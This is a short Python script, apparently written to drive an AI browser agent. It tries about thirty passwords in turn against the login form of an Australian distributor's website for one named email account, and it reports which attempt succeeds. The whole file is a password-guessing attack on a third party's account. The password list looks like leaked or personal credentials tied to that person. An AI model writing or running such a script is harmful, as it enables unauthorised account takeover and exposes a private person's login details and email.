import subprocess, time

def run(cmd):
    return subprocess.run(cmd, shell=True, capture_output=True, text=True)

passwords = [
    "dayboro1", "Brisbane77", "Cra!g1954!@#", "standgrebe3YpXy",
    "password", "admin", "sunday1", "M@rburg12", "dinny123#", "abc123",
    "password18", "CKaffiliate", "Hoodini22", "dinny99", "37552565",
    "dinny999", "zephyrrussian", "Jetski06", "Rusty99$", "sla2pu6s",
    "37552565", "Hoodini16", "CJWctb1953", "grwhit17", "ew2406gr",
    "ov3state", "Ov3stat3s", "Chartres28", "Baxter10", "+Cashflow+"
]

print("Testing login for tony@comptechexress.net")
print("=" * 50)

for pwd in passwords:
    run("agent-browser navigate 'https://www.xitdistribution.com.au/'")
    time.sleep(0.5)
    
    # Type email
    result = run(f'agent-browser type "tony@comptechexress.net" "@e5"')
    # Type password
    result = run(f'agent-browser type "{pwd}" "@e6"')
    # Click log in
    result = run('agent-browser click "@e8"')
    time.sleep(1)
    
    # Check result
    snap = run("agent-browser snapshot").stdout
    if "XiT Distribution Home" in snap:
        status = "SUCCESS"
    else:
        status = "FAILED"
    print(f"  {pwd:25s} -> {status}")
